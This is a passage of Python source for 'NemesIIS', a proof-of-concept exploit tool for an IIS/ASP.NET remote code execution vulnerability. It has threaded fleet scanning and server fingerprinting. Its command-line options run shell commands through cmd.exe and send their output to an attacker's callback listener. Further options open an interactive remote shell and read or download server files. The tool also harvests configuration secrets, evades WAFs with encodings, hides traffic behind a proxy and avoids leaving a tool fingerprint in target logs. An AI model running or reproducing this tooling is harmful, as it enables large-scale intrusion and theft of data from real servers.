        except DryRunBlocked as blocked:
            # Do not tear the shell down in dry-run: the operator is previewing a
            # sequence, so each line should show what would go out.
            print("DRY-RUN: %s -- no socket opened" % blocked)
        except Exception as error:
            print("command failed: %s" % error)
        print("")
    print("shell: %d command(s) dispatched" % count)
    return 0


def run_contrib_carriers(args):
    """Enumerate the carrier components present on a host you can read, and print a
    ready-to-paste carriers.txt fragment.

    Why this exists: the corpus is only as good as its carrier list, and the list can
    only grow from real machines -- the WinSxS folder hash is not derivable from the
    component identity. Asking people to run a command and hand-format the output
    means the list never grows. This runs the enumeration through the tool's own
    read machinery on a host the operator already has access to, and emits the exact
    format the data file wants, with provenance filled in.

    Read-only: one `dir /b` of the WinSxS store plus the harness's own temp files.
    It does not exploit anything -- it reuses an existing access path.

    Authorisation: this will not give you access you do not already have, but it
    talks to a host. Only point it at systems you are authorised to test.
    """
    cmd = "dir /b " + HARVEST_CMD_DIR
    print("CONTRIB target=%s cmd=%s" % (args.target, cmd))
    name, out, err = _harvest_exec(args, cmd)
    if out is None and err is None:
        print("CONTRIB-VERDICT target=%s found=0 new=0 note=no readable output -- "
              "needs an existing code-execution or read path on the target"
              % args.target)
        return 2

    found, new = contrib_parse((out or "") + "\n" + (err or ""))
    have = set(WINSXS_DIRS)
    print("CONTRIB-VERDICT target=%s found=%d new=%d via=%s"
          % (args.target, len(found), len(new), name))
    if not found:
        print("note: no aspnet_webadmin components matched; the store may be on "
              "another drive or the pattern found nothing")
        return 1

    print("")
    print("# --- paste into nemesiis/data/carriers.txt (then re-run `--coverage`) ---")
    for n in found:
        arch = arch_of(n) or "?"
        fam = family_of(n) or "?"
        ver = version_of(n) or "?"
        marker = "" if n in have else "   # NEW"
        print("%-70s # %-6s %-8s %-14s [host-harvested]%s"
              % (n, arch, fam, ver, marker))
    if new:
        print("")
        print("# %d name(s) above are not in this tool's corpus. Adding them widens "
              "coverage for hosts of this generation -- please send a PR." % len(new))
    elif found:
        print("")
        print("# every name above is already in the corpus -- this host adds nothing new")
    return 0


def _resolve_base(host, connect_timeout):
    if "://" in host:
        return host
    for scheme, port in (("https", 443), ("http", 80)):
        try:
            s = socket.create_connection((host, port), timeout=connect_timeout)
            s.close()
            return scheme + "://" + host
        except OSError:
            continue
    return None


def _fleet_one(host, args):
    """One fleet probe. Returns (host, scheme, status, winsxs_tail, result, full_name);
    result starts with MARKER on a hit so the TSV is resumable. TSV shape unchanged."""
    return _fleet_one_ex(host, args)[:6]


def _fleet_one_ex(host, args):
    """internal: _fleet_one + (winning_depth, in_scope); no TSV changes.

    Sweep carriers × every requested traversal depth (args.dots repeatable /
    comma-list; default [8]); stop at first marker. Result prefixes are additive:
      MARKER:<x> hit (existing)
      IN_SCOPE:<c> in-scope IIS/ASP.NET but no carrier×depth marker; not proven
                   patched (corpus miss / depth / webroot issue possible)
      NOT:<c> no marker, no in-scope fingerprint (existing; ERR / NR preserved)
      NOT:ERR transport error with no marker
      NOT:NR no response with no marker
    `winning_depth` is set only on MARKER; `in_scope` when IIS/ASP.NET headers
    were fingerprinted or a marker was produced."""
    scheme = "-"
    base = _resolve_base(host, args.connect_timeout)
    if not base:
        return host, "-", "unreachable", "", "NOT:unreachable", "", None, False
    scheme = base.split("://", 1)[0]
    if getattr(args, "smart", False):
        import copy as _copy
        fp = fingerprint(host, args)
        verdict = (fp or {}).get("verdict", "OTHER")
        st = str((fp or {}).get("status", "-"))
        if verdict in ("OTHER", "SKIP-HTTPAPI"):
            return host, scheme, st, "", "NOT:not-iis", "", None, False
        if verdict == "OWA":
            return host, scheme, st, "", "NOT:owa", "", None, False
        args = _copy.copy(args)
        args.banner_token = (fp or {}).get("iis_token") or None
    last = "NO RESPONSE"
    scope_seen = False
    shape_checked = False   # one benign probe settles 400=shape vs 400=name
    shape_rejected = False
    depths = dots_values(args)
    host_header = getattr(args, "host_header", None)
    miss_map = {} if args.no_cache else miss_map_for(base, host_header)
    triage_winner = profile_for(base).get("winsxs")
    for name in target_names(args, base):
        # negative cache: never re-probe a fully-covered hard miss.
        if (name and name != triage_winner and depths
                and set(depths) <= missed_depths(miss_map, name)):
            _stat_inc("cached_miss_skipped")
            continue
        hard_depths, last_status, probed = set(), None, False
        for dots in depths:
            if dots in missed_depths(miss_map, name):
                _stat_inc("cached_depth_skipped")
                continue
            nonce = uuid.uuid4().hex[:8]
            body = build_body(nonce, tag=args.tag)
            path = path_universal(name, body, base_path=args.base_path, dots=dots)
            try:
                h, p, t, req = build_request(base, path, None, args.host_header)
            except SystemExit:
                return host, scheme, "BADURL", "", "NOT:badurl", "", None, False
            try:
                r = send_retry(h, p, t, req, args.timeout, True, retries=args.retries,
                               backoff=args.backoff, connect_timeout=args.connect_timeout)
                head, bd = response_body(r)
                status = head.split(b"\r\n")[0].decode("latin-1") if head else "NO RESPONSE"
            except OSError as error:
                head, bd = b"", b""
                status = "ERR:" + str(error)[:48]
            if not probed:
                probed = True
                _stat_inc("carriers_tried")
            scope_seen = scope_seen or response_in_scope(head)
            m = re.search(rb"NEMESIIS-RCE:[A-Za-z0-9][A-Za-z0-9._-]{2,63}", bd)
            if m:
                return (host, scheme, status, (name or "").split("none_")[-1],
                        "MARKER:" + m.group(1).decode("latin-1"), name or "",
                        dots, True)
            last = status
            if miss_status(status):
                hard_depths.add(dots)
                last_status = status
            if args.delay:
                time.sleep(args.delay)
        # A 400 could be 'wrong name' or 'this host refuses the shape'. One benign
        # same-length request measures which, instead of spending the remaining
        # carriers (measured: 186 requests, ~240 s per host).
        if (not shape_checked and last and " 400 " in str(last)
                and str(last).startswith("HTTP/")):
            shape_checked = True
            if " 400 " in shape_control(base, path, args):
                shape_rejected = True
                break
        # cache the carrier's hard misses (4xx only) for later runs.
        if not args.no_cache and name and hard_depths:
            record_miss(base, name, last_status, hard_depths, host_header)
    if shape_rejected:
        # The same-length benign request was refused too, so the SHAPE is the
        # problem, not the name. 'not vulnerable' here would be a lie.
        return host, scheme, "PATH-REJECTED", "", "NOT:path", "", None, False
    mm = re.search(r"\b([1-5]\d{2})\b", last or "")
    code = mm.group(1) if mm else ("ERR" if last.startswith("ERR:") else "NR")
    result = ("IN_SCOPE" if scope_seen else "NOT") + ":" + code
    return host, scheme, last, "", result, "", None, scope_seen




def shape_control(base, path, args):
    """Is a 400 about the NAME or about the SHAPE? One benign request decides.

    Sends a path of the SAME LENGTH made only of inert characters. If that also
    returns 400, the host is refusing the request *shape* -- a URL/segment limit or
    request filtering -- and no carrier name can help: measured 186 requests and
    ~240 s per host spent discovering this the hard way.

    Returns the control's status line, or "" when the probe could not be sent.
    """
    if not base or not path:
        return ""
    pad = max(8, len(path) - 8)
    benign = "/" + ("a" * (pad - 5)) + "/x.asp"
    try:
        host, port, tls, req = build_request(
            base, benign, None, getattr(args, "host_header", None))
        _f, status, _h, _b = attempt(
            host, port, tls, req, args.timeout, args.insecure, args.verbose,
            1, 0.0, args.connect_timeout)
        return status or ""
    except Exception:
        return ""

def _fleet_settled(result):
    """True when a fleet row is a real answer and need not be retried.

    Settled: a hit (MARKER/IN_SCOPE) or an actual HTTP status (NOT:404, NOT:500).
    Transient: a timeout, an unreachable host, a malformed target -- those may differ
    on the next run and are retried.

    This replaced ``result.startswith("MARKER")``, which treated *only* positives as
    done. On a fleet where almost every host is negative that made resume a no-op: the
    whole list was rescanned on every run, and the header was rewritten each time
    because the done-set was empty. Observed 2026-12-10 while sweeping a 40-host list.
    """
    if not result:
        return False
    if result.startswith(("MARKER", "IN_SCOPE")):
        return True
    return result.startswith("NOT:") and result[4:].isdigit()


# --------------------------------------------------------------------------- #
# --fingerprint : ONE benign request, then decide which carriers are worth it  #
# --------------------------------------------------------------------------- #
def _hdrs(head):
    """Lowercased header name -> list of values, from a raw response head."""
    out = {}
    for line in (head or b"").split(b"\r\n")[1:]:
        k, _, v = line.partition(b":")
        if not k.strip():
            continue
        out.setdefault(k.strip().lower().decode("latin-1", "replace"),
                       []).append(v.strip().decode("latin-1", "replace"))
    return out


def _h1(h, name):
    v = h.get(name) or []
    return v[0] if v else ""


# Edge/proxy markers: if any of these is present the response came from a CDN or a
# reverse proxy, so a negative says nothing about the origin server behind it.
_EDGE_HDRS = ("cf-ray", "cf-cache-status", "x-cache", "x-served-by", "x-varnish",
              "x-akamai-request-id", "akamai-grn", "x-fastly-request-id",
              "x-azure-ref", "x-cdn")
_EDGE_SERVER = ("cloudflare", "akamai", "cloudfront", "varnish", "fastly", "azure")
# Exchange/OWA specific: identifies the app class before any carrier is spent.
_EXCH_HDRS = ("x-owa-version", "x-feserver", "x-diaginfo", "x-beserver",
              "x-calculatedbetarget", "x-mailboxserver")


def _classify(head):
    """Pure classification of one response head -> verdict + routing hints.

    Split out of fingerprint() so it can be tested offline against synthetic headers.
    The verdict decides *where to spend requests*; it never decides vulnerability.
    """
    h = _hdrs(head)
    server = _h1(h, "server")
    powered = _h1(h, "x-powered-by")
    aspnet = _h1(h, "x-aspnet-version")
    mvc = _h1(h, "x-aspnetmvc-version")
    cookies = " ".join(h.get("set-cookie") or [])
    low_srv = server.lower()

    httpapi = "microsoft-httpapi" in low_srv
    edge = [k for k in _EDGE_HDRS if h.get(k)] or [t for t in _EDGE_SERVER if t in low_srv]
    exch = [k for k in _EXCH_HDRS if h.get(k)]
    owa_ver = _h1(h, "x-owa-version")
    aspnet_cookie = ("ASP.NET_SessionId" in cookies) or (".ASPXAUTH" in cookies)
    sharepoint = bool(_h1(h, "microsoftsharepointteamservices")
                      or _h1(h, "x-sharepointhealthscore"))

    iis = iis_from_server(server) or iis_from_server(powered)
    cov = coverage_for_iis(iis) if iis else None
    if aspnet.startswith("2.0."):
        family = "netfx-"
    elif aspnet.startswith("4.0."):
        family = "netfx4-"
    elif aspnet_cookie:
        family = "unknown-but-ASP.NET (version header suppressed)"
    else:
        family = "unknown"

    if httpapi:
        verdict = "SKIP-HTTPAPI"
    elif exch:
        verdict = "OWA"
    elif sharepoint:
        verdict = "SHAREPOINT"
    elif edge:
        verdict = "BEHIND-EDGE"
    elif iis:
        verdict = "IIS"
    elif aspnet or aspnet_cookie:
        verdict = "ASPNET-OTHER"
    else:
        verdict = "OTHER"

    return {"server": server, "powered_by": powered, "aspnet": aspnet, "mvc": mvc,
            "iis_token": iis, "family": family, "coverage": cov, "verdict": verdict,
            "edge": edge, "exchange": exch, "owa_version": owa_ver,
            "aspnet_cookie": aspnet_cookie, "sharepoint": sharepoint}


def fingerprint(target, args):
    """One GET to `/` -> liveness, tech stack, and which carriers are worth trying.

    Why this exists: a sweep otherwise picks carriers blind. `Server` pins the IIS
    generation (8.0 = Server 2012, 8.5 = 2012 R2, 10.0 = 2016+), and
    `X-AspNet-Version` splits the .NET branch (2.0.50727 -> netfx-, 4.0.30319 ->
    netfx4-). All of it comes from a request that writes nothing and runs nothing.

    **Fingerprints route work; they never override a marker.** A positive stays a
    positive no matter what the banner says. The reverse is not true: a negative on a
    host behind a CDN, or one answering `Microsoft-HTTPAPI` with no IIS site, must not
    be read as "patched" -- that is why those get their own verdicts rather than a
    plain miss.
    """
    base = _resolve_base(target, args.connect_timeout)
    if not base:
        return {"host": target, "reachable": False, "verdict": "UNREACHABLE"}
    host, port, tls, req = build_request(base, "/", None, getattr(args, "host_header", None))
    # One shot, no retry: a fingerprint wants the headers an error page also carries.
    # Retrying (the sweep default is 3 with backoff) tripled the cost per host on a
    # fleet where most answers are 4xx, which is what made this mode 10 s/host against
    # a 102 ms RTT.
    found, status, head, body = attempt(
        host, port, tls, req, args.timeout, args.insecure, args.verbose,
        1, 0.0, args.connect_timeout)

    c = _classify(head)
    out = {"host": target, "reachable": True, "status": status, "marker": bool(found)}
    out.update(c)
    return out


def run_fingerprint(args):
    """--fingerprint, single target or a fleet. One benign request per host."""
    hosts = [args.target] if args.target else []
    if args.fleet:
        with open(args.fleet) as fh:
            hosts = [x.strip() for x in fh if x.strip() and not x.startswith("#")]
    results = []
    for t in hosts:
        r = fingerprint(t, args)
        results.append(r)
        if not r.get("reachable"):
            print("FP host=%s verdict=%s" % (t, r["verdict"]), flush=True)
        else:
            cov = r.get("coverage") or {}
            corpus = ("HELD:" + ",".join(cov.get("held_versions", []))) if cov and cov.get("held") \
                else (("MISSING:" + str(cov.get("netfx_build", ""))) if cov else "n/a")
            extra = []
            if r["exchange"]:
                extra.append("exch=" + ",".join(r["exchange"]))
            if r["edge"]:
                extra.append("edge=" + ",".join(r["edge"][:2]))
            if r["owa_version"]:
                extra.append("owa=" + r["owa_version"])
            if r["aspnet_cookie"]:
                extra.append("aspnet_cookie=yes")
            print("FP host=%s status=%s verdict=%s server=%s aspnet=%s family=%s iis=%s "
                  "corpus=%s %s"
                  % (t, r["status"], r["verdict"], r["server"] or "-",
                     r["aspnet"] or "-", r["family"], r["iis_token"] or "-",
                     corpus, " ".join(extra)), flush=True)
        if args.delay:
            time.sleep(args.delay)
    if args.json:
        print(json.dumps(results, indent=1))
    return 0


def run_fleet(args):
    """--fleet: threaded, paced marker check; writes a resumable TSV (host, scheme,
    status, winsxs_tail, result) and prints HIT lines (plus CHECK lines with --check)."""
    import concurrent.futures as cf
    import threading
    with open(args.fleet) as fh:
        hosts = [h.strip() for h in fh if h.strip() and not h.startswith("#")]
    out_path = args.out or (args.fleet + ".tsv")
    done = set()
    try:
        for line in open(out_path):
            p = line.rstrip("\n").split("\t")
            if len(p) >= 5 and p[0] and p[0] != "host" and _fleet_settled(p[4]):
                done.add(p[0])
    except OSError:
        pass
    todo = [h for h in hosts if h not in done]
    lock = threading.Lock()
    with open(out_path, "a", buffering=1) as out:
        if not done and os.path.getsize(out_path) == 0:
            out.write("host\tscheme\tstatus\twinsxs_tail\tresult\n")
        print("fleet: %d hosts, %d already done, workers=%d delay=%.2f"
              % (len(hosts), len(hosts) - len(todo), args.workers, args.delay), flush=True)

        def run(h):
            details = _fleet_one_ex(h, args)
            row = details[:5]
            result = row[4]
            in_scope = bool(details[7]) or result.startswith("MARKER") or result.startswith("IN_SCOPE")
            with lock:
                out.write("\t".join(row[:5]) + "\n") # TSV columns unchanged
            if result.startswith("MARKER"):
                if not args.no_cache and details[5]:
                    save_profile(row[0], scheme=row[1], winsxs=details[5], marker=result)
                depth_part = (" depth=%d" % details[6]) if details[6] is not None else ""
                print("HIT  %-34s %s  %s in_scope=true%s"
                      % (row[0], row[2], result, depth_part), flush=True)
            elif args.check:
                in_scope_part = " in_scope=%s" % ("true" if in_scope else "false")
                if result.startswith("IN_SCOPE"):
                    print("CHECK host=%s status=%s verdict=IN_SCOPE winsxs=%s%s "
                          "note=%s result=%s"
                          % (row[0], row[2], row[3] or "-", in_scope_part,
                             IN_SCOPE_NOTE, result), flush=True)
                elif result == "NOT:path":
                    print("CHECK host=%s status=PATH-REJECTED verdict=NOT TESTED "
                          "winsxs=- in_scope=false note=host refuses the request shape "
                          "(URL/segment limit or request filtering), measured with a "
                          "same-length benign request -- the host was NOT tested "
                          "result=%s" % (row[0], result), flush=True)
                elif result == "NOT:not-iis":
                    print("CHECK host=%s status=%s verdict=NOT VULNERABLE winsxs=- "
                          "in_scope=false note=no ASP.NET pipeline visible in the banner "
                          "(nginx/openresty/HTTPAPI) -- no carrier could resolve "
                          "result=%s" % (row[0], row[2], result), flush=True)
                elif result == "NOT:owa":
                    print("CHECK host=%s status=%s verdict=NOT VULNERABLE winsxs=- "
                          "in_scope=false note=Exchange/OWA detected -- a 302 to the OWA "
                          "error page is the documented NEGATIVE; see OWA-NOTES "
                          "result=%s" % (row[0], row[2], result), flush=True)
                else:
                    cv, cn = check_verdict(row[2], False)
                    cap = int(getattr(args, "max_names", 0) or 0)
                    if cap and not result.startswith("MARKER"):
                        cn += (" -- PARTIAL: stopped after %d carriers (--max-names); this "
                               "is not evidence of absence" % cap)
                    print("CHECK host=%s status=%s verdict=%s winsxs=%s%s note=%s result=%s"
                          % (row[0], row[2], cv, row[3] or "-", in_scope_part,
                             cn, result), flush=True)
            return details

        with cf.ThreadPoolExecutor(max_workers=max(1, args.workers)) as ex:
            results = list(ex.map(run, todo))
        hits = sum(1 for r in results if r[4].startswith("MARKER"))
        print("DONE. hits this run: %d, cumulative in %s: %d"
              % (hits, out_path, len(done) + hits), flush=True)
        if getattr(args, "stats", False):
            print_stats(args)               # fleet-wide aggregate (all workers)
    return 1 if hits else 0


def main():
    parser = argparse.ArgumentParser(
        description="CVE-2026-142748 (NemesIIS) PoC. Default mode is a harmless "
                    "marker; --cmd/--callback weaponize it. Authorized testing only.")
    parser.add_argument("--target",
                        help="base URL of one IIS site, e.g. https://iis.example.com "
                             "(not required with --fleet)")
    parser.add_argument("--cmd", help="shell command to run via cmd.exe "
                                      "(stdout returned in the response, or exfiltrated)")
    parser.add_argument("--callback", help="URL of your HTTP listener; command stdout is "
                                           "sent as ?d=<urlencoded output> (implies --cmd)")
    parser.add_argument("--compact", action="store_true",
                        help="minimal WScript.Shell payload (~240 decoded chars) for sites that "
                             "enforce http.sys UrlSegmentMaxLength (260)")
    parser.add_argument("--header-cmd", action="store_true",
                        help="carry the command in the X request header (no URL length/slash "
                             "limit); a short marker is still emitted so hits are confirmed")
    parser.add_argument("--proc", action="store_true",
                        help="non-COM execution (cssxn technique): spawn the exe/args carried in the "
                             "X and Y headers via Diagnostics.Process.Start — works where WScript.Shell "
                             "COM is blocked (blind; confirm via OOB)")
    parser.add_argument("--simple", action="store_true",
                        help="simpler variant (cssxn): inject into a real VB .aspx page via '..%%20/' "
                             "traversal — no WinSxS directory name needed (see --page)")
    parser.add_argument("--page", default="Default.aspx",
                        help="with --simple: target VB .aspx virtual path (default "
                             "Default.aspx); may include subdirectories (e.g. "
                             "owa/auth/logon.aspx -- the Gadget-C 'existing page' "
                             "variant rides the last path component)")
    parser.add_argument("--page-lang", choices=["vb", "none", "c#"], default="vb",
                        help="with --simple --page: the page's Language-directive state, the "
                             "Gadget-C precondition. vb = the page declares VB; none = no "
                             "Language directive (machine.config defaultLanguage=vb, so it "
                             "still compiles as VB -- exactly why the WinSxS carrier works). "
                             "Both produce identical request bytes; the flag records the "
                             "precondition and refuses invalid targets: a C#-declared page "
                             "(e.g. OWA logon.aspx) is NOT a valid Gadget-C target "
                             "(VulnCheck/iceberg-deep: 'A C# page will not satisfy this "
                             "variant')")
    parser.add_argument("--pad", type=int, default=None,
                        help="pad length. Default (universal chain): the 's' pad segment after "
                             "default.aspx -- default 42, the known-good value for an 18-char "
                             "C:\\inetpub\\wwwroot webroot; 0 omits the segment. With --simple: "
                             "the 'A' shim length (default: auto-pad the decoded injection to "
                             "242 chars)")
    parser.add_argument("--pad-auto", action="store_true",
                        help="scale the s-pad from the webroot length instead of a fixed 42: "
                             "pad = max(0, 42 - (webroot_len - 18)). Searchlight: the path checked "
                             "by IsSuspiciousPhysicalPath is webroot + request path, so a long "
                             "webroot reaches the 260-char skip threshold sooner and needs less "
                             "pad (Exchange /owa/auth, ~74 chars, needs none). Requires "
                             "--webroot-len; mutually exclusive with an explicit --pad")
    parser.add_argument("--webroot-len", type=int, default=None, metavar="N",
                        help="physical length in chars of the site's webroot (18 for "
                             "C:\\inetpub\\wwwroot, ~74 for Exchange "
                             "C:\\Program Files\\...\\owa\\auth) -- implies --pad-auto")
    parser.add_argument("--webroot-preset", choices=sorted(WEBROOT_PRESETS), default=None,
                        metavar="NAME",
                        help="known app webroot, implying --pad-auto --webroot-len: "
                             "default = C:\\inetpub\\wwwroot (18, the only "
                             "LIVE-CALIBRATED length: the pad bisection proved "
                             "pad 42 there); owa = Exchange "
                             "C:\\Program Files\\...\\owa\\auth (74, exact count, "
                             "matches the Searchlight ~74); rdweb = "
                             "C:\\Windows\\Web\\RDWeb\\Pages (26); wsus = "
                             "C:\\Program Files\\Update Services\\WebServices\\"
                             "ClientWebService (61). owa/rdweb/wsus are ESTIMATES "
                             "pending live calibration -- only 'default' has a "
                             "live-proven pad")
    parser.add_argument("--read", metavar="PATH",
                        help="read a file on the server in-band (no COM, no process spawn) and "
                             "reflect its contents -- the practical replacement for `type` on a "
                             "host where exec is sandboxed")
    parser.add_argument("--native", choices=["whoami", "os", "dir", "dirs", "tcp"],
                        help="info without a process: whoami, os, dir (list --path), "
                             "dirs (subdirectories in --path), tcp (connect-test HOST:PORT from --path)")
    parser.add_argument("--path", help="--native dir/dirs: directory; --native tcp: HOST:PORT")
    parser.add_argument("--download", metavar="PATH",
                        help="exfil a remote file in-band as base64 (no COM, no process) -- "
                             "for binaries that --read would mangle; saved to --out")
    parser.add_argument("--out", help="local path to save --download output (default: basename)")
    parser.add_argument("--disclose", metavar="PATH",
                        help="READ-ONLY source-code disclosure (Searchlight second-order bug #1): "
                             "ask the *.js StaticFileHandler to serve the physical path of a .aspx "
                             "via /(X(A))/<PATH>.js/ssssss/..?\\..\\\\\\?q=1 and print the returned "
                             "source. PATH is webroot-relative (e.g. Default.aspx). Standalone GET")
    parser.add_argument("--disclose-bytes", type=int, default=4096,
                        help="--disclose: max source bytes printed/reported (default 4096)")
    parser.add_argument("--uniq-len", type=int, default=6,
                        help="random padding length before the injection segment to defeat .cctor "
                             "caching (default 6)")
    parser.add_argument("--file", dest="target_rel",
                        help="deterministic alternative to the WinSxS tail: a path under C:\\Windows "
                             "(e.g. Microsoft.NET/Framework64/v4.0.30319/ASP.NETWebAdminFiles/default.aspx)")
    parser.add_argument("--winsxs", action="append",
                        help="WinSxS directory name that holds default.aspx; repeatable, "
                             "replaces the built-in names")
    parser.add_argument("--host-header",
                        help="override the Host header (connect to the URL host but present this "
                             "vhost) -- for name-based virtual hosts behind one IP")
    parser.add_argument("--arch", choices=["auto", "amd64", "x86", "arm64"], default="auto",
                        help="try WinSxS names for this architecture first (64-bit app pools are "
                             "amd64 by default; default auto = x86 first, amd64 second, arm64 last "
                             "-- triage drops arm64 unless it is explicitly requested here or "
                             "via --all-arch; a triage sweep is therefore BLIND to arm64-only "
                             "hosts)")
    parser.add_argument("--all-arch", action="store_true",
                        help="keep the arm64 carriers in --triage (normally skipped there as a "
                             "depth-8 x86-first cost cut). RECALL: without this (or --arch arm64), "
                             "a --triage sweep result carries NO arm64 evidence -- an arm64-only "
                             "host would be reported as a miss")
    parser.add_argument("--triage", action="store_true",
                        help="staged depth profile: try the base-rate-ordered carrier list at "
                             "depth 8 ONLY, then stop. Escalate only on explicit operator request "
                             "(re-run with --exhaustive or --dots). Not combinable with "
                             "--dots/--exhaustive")
    parser.add_argument("--exhaustive", action="store_true",
                        help="staged depth profile: exactly the old `--dots 8,12,16` sweep "
                             "(every carrier x 3 depths). Not combinable with --dots/--triage")
    parser.add_argument("--stats", action="store_true",
                        help="print per-run request accounting (STATS line): wire requests sent "
                             "(incl. transport retries), carriers tried, depths used, cache "
                             "winner reused, cached misses/depths skipped; --json carries it as "
                             "the \"stats\" field")
    parser.add_argument("--profile", metavar="PATH",
                        help="use this profiles.json instead of the one next to this file "
                             "(e.g. a throwaway copy; default: built-in path)")
    parser.add_argument("--traversal-enc", choices=sorted(TRAVERSAL_ENCODINGS), default="raw",
                        help="encoding of the '...' traversal segments (WAF evasion; default raw)")
    parser.add_argument("--backslash-enc", choices=sorted(BACKSLASH_ENCODINGS), default="raw",
                        help="encoding of the '\\\\..' traversal tail (WAF evasion; default raw)")
    parser.add_argument("--breakout-enc", choices=sorted(BREAKOUT_ENCODINGS), default="raw",
                        help="breakout characters: curly quotes + line separator (WAF evasion; "
                             "default raw)")
    parser.add_argument("--base-path", default="/",
                        help="application virtual directory holding the page (e.g. /owa/auth "
                             "for an Exchange OWA sub-app); traversal is measured from here")
    parser.add_argument("--split", action="store_true",
                        help="multi-segment payload split (q99266/cssxn iis2shell): pack the "
                             "injected VB into path segments of at most --split-chars decoded "
                             "chars (default 240, under the http.sys per-segment budget), each "
                             "continuation segment starting with U+2028 and each non-final "
                             "segment closed with a ' comment; traversal depth scales "
                             "dots += n-1 and the backslash tail += 2(n-1). For payloads that "
                             "exceed the per-segment bound; a payload that fits one segment "
                             "stays byte-identical to the default form. Universal chain only")
    parser.add_argument("--split-chars", type=int, default=None, metavar="N",
                        help="with --split: per-segment decoded-char budget (default 240; "
                             "16..2000; implies --split). Small values exercise the "
                             "multi-segment mechanics with the short marker payload")
    parser.add_argument("--dots", action="append", default=None, metavar="N[,N...]",
                        help="number of '...' parent segments; raise it for a deep webroot "
                             "(must be >= the depth from the app root to C:\\). "
                             "Repeatable and/or comma-list (e.g. --dots 8,12,16); "
                             "with --check / --fleet, sweep every carrier × each depth, "
                             "stopping at the first marker. Default 8")
    parser.add_argument("--nonce",
                        help="8 lowercase hex digits appended to the request path "
                             "(default: random, so each run compiles a fresh page)")
    parser.add_argument("--timeout", type=float, default=15.0, help="socket timeout in seconds")
    parser.add_argument("--connect-timeout", type=float, default=8.0,
                        help="TCP/TLS connection timeout in seconds (default 8)")
    parser.add_argument("--retries", type=int, default=3,
                        help="retries per request on connection errors / dropped handshakes (default 3)")
    parser.add_argument("--backoff", type=float, default=1.0,
                        help="seconds multiplied by attempt number between retries (default 1.0)")
    parser.add_argument("--attempts", type=int, default=2,
                        help="tries per WinSxS name, fresh nonce each, when a miss looks transient "
                             "(5xx / empty response) -- rides out load-balanced hosts (default 2)")
    parser.add_argument("--delay", type=float, default=0.0,
                        help="seconds to sleep between requests (be polite on shared/gov hosts)")
    parser.add_argument("--harvest", nargs="?", const="winsxs", default=None,
                        choices=["winsxs", "keys", "secrets", "autogen", "all"], metavar="MODE",
                        help="bare (or 'winsxs'): after a hit, read the host's exact "
                             "aspnet_webadmin names and cache them (unchanged legacy "
                             "behavior). 'keys'/'secrets'/'all': standalone READ-ONLY "
                             "'autogen': EXPERIMENTAL -- reflect runtime key fields (config harvest cannot see "
                               "AutoGenerate keys); measured 2026-12-13 it reaches the field but "
                               "recovers no key material, and it never claims 'none'. "
                               "post-RCE impact demonstration through the --exec-split "
                             "machinery (spawn + two read-backs; only writes its own "
                             "temp files). keys = machineKey mode per app (explicit vs "
                             "AutoGenerate; path + mode + validation alg only, key "
                             "material never printed); secrets = the ITW findstr sweep "
                             "shape over the app roots (which file holds which secret "
                             "class + ONE redacted context line; passwords redacted); "
                             "all = both. --json for a machine-readable form; exit 1 "
                             "when any finding rows")
    parser.add_argument("--user-agent", metavar="STRING",
                        help="User-Agent to send (default: a generic browser string). "
                             "The default no longer names the tool, because that was "
                             "a fingerprint in every target's logs")
    parser.add_argument("--proxy", metavar="HOST:PORT",
                        help="route requests through an HTTP proxy (CONNECT for https, "
                             "absolute-URI for http) -- for interception or for not "
                             "sourcing traffic from your own egress")
    parser.add_argument("--shell", action="store_true",
                        help="interactive REPL over the exec primitive: type a command, "
                             "get its output. NOT a persistent session -- each line is a "
                             "fresh request (the payload runs once per compilation)")
    parser.add_argument("--shell-no-local", action="store_true",
                        help="with --shell, disable the '!' local-command escape")
    parser.add_argument("--selftest", action="store_true",
                        help="verify this installation offline (data file + request "
                             "digests); contacts nothing, needs no target")
    parser.add_argument("--winsxs-file", metavar="PATH",
                        help="read carrier names from PATH instead of the bundled "
                             "data file -- for trying names harvested with "
                             "--contrib-carriers without editing the package")
    parser.add_argument("--contrib-carriers", action="store_true",
                        help="enumerate the aspnet_webadmin carrier components present on "
                             "a host you can already read, and print a ready-to-paste "
                             "carriers.txt fragment (read-only; helps grow the corpus)")
    parser.add_argument("--harvest-out", default=HARVEST_OUT_DEFAULT,
                        help="--harvest keys/secrets/all: temp-file prefix (default "
                             "C:\\Windows\\Temp\\nrs_hv_ -> nrs_hv_o.txt / nrs_hv_e.txt, "
                             "the only files the mode writes)")
    parser.add_argument("--harvest-roots", default=HARVEST_ROOTS_DEFAULT,
                        help="--harvest keys/secrets/all: comma-separated app-root "
                             "directories searched (default C:\\inetpub, which covers "
                             "wwwroot and its sub-apps; the ITW command used "
                             "C:\\inetpub\\wwwroot)")
    parser.add_argument("--harvest-names", type=int, default=HARVEST_NAMES_DEFAULT,
                        help="--harvest keys/secrets/all: cap the WinSxS names tried, so "
                             "a process-sandboxed host is not hammered (default 6)")
    parser.add_argument("--no-cache", action="store_true",
                        help="ignore/write the per-host profile cache (profiles.json)")
    parser.add_argument("--insecure", action="store_true", help="skip TLS certificate verification")
    parser.add_argument("--dry-run", action="store_true", help="print the requests instead of sending")
    parser.add_argument("--decode", action="store_true", help="with --dry-run, also print the injected VB")
    parser.add_argument("--verbose", action="store_true",
                        help="print response headers and a body preview")
    parser.add_argument("--fingerprint", action="store_true",
                        help="ONE benign GET / per host: liveness + Server/"
                             "X-AspNet-Version banner, and which carrier family that "
                             "implies (netfx- vs netfx4-) with a corpus HELD/MISSING "
                             "verdict. Works with --fleet. Sends no payload.")
    parser.add_argument("--max-names", type=int, default=0, metavar="N",
                        help="cap carriers tried per host (0 = no cap). A 400/404 host "
                             "otherwise costs every carrier x every depth: measured "
                             "~186 requests and ~240s per host on a fleet. Results from a "
                             "capped run are PARTIAL and are labelled as such -- they "
                             "are not evidence of absence.")
    parser.add_argument("--smart", action="store_true",
                        help="fleet mode: ONE benign GET per host first. Hosts with no "
                             "ASP.NET pipeline are skipped, and carriers are ordered so "
                             "the banner's generation is tried first. No carrier is ever "
                             "dropped, so recall is unchanged.")
    parser.add_argument("--check", action="store_true",
                        help="marker-only verdict + response attribution + corpus-coverage "
                             "annotation (one line; --json for JSON, the coverage object rides "
                             "as \"coverage\"). Never weaponized: sends no command. when "
                             "the target's IIS generation has no held netfx- 2.0/3.5 carrier, the "
                             "verdict note gains a CORPUS-GAP sentence (a non-marker result "
                             "there is VACUOUS, not tested-and-negative); coverage=unknown when "
                             "the generation cannot be known (state it with --iis-version)")
    parser.add_argument("--iis-version", metavar="TOKEN", default=None,
                        help="with --check: state the target's IIS generation when the Server "
